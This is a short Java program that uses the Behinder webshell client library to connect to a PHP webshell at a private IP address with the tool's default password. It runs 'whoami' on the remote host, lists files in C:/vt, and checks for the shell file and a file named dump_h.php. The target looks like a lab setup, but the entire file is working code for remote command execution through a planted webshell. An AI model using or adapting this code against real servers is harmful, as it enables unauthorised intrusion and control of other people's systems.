import net.rebeyond.behinder.core.ShellService;
import org.json.JSONObject;

public class T2 {
    public static void main(String[] a) throws Exception {
        JSONObject sh = new JSONObject();
        sh.put("url", "http://192.168.142.137:8085/a_round2_form_encresp.php");
        sh.put("type", "php");
        sh.put("password", "rebeyond");
        sh.put("transProtocolId", 39);
        sh.put("id", 0);
        sh.put("headers", "");
        ShellService svc = new ShellService(sh);
        System.out.println("[1] doConnect=" + svc.doConnect());
        JSONObject r = svc.runCmd("whoami", "C:/");
        System.out.println("[2] runCmd status=" + r.getString("status") + " msg=" + r.getString("msg").trim());
        JSONObject ls = svc.listFiles("C:/vt");
        System.out.println("[3] listFiles status=" + ls.getString("status"));
        String msg = ls.getString("msg");
        System.out.println("    has a_round2_form_encresp.php=" + msg.contains("a_round2_form_encresp.php"));
        System.out.println("    has dump_h.php=" + msg.contains("dump_h.php"));
    }
}
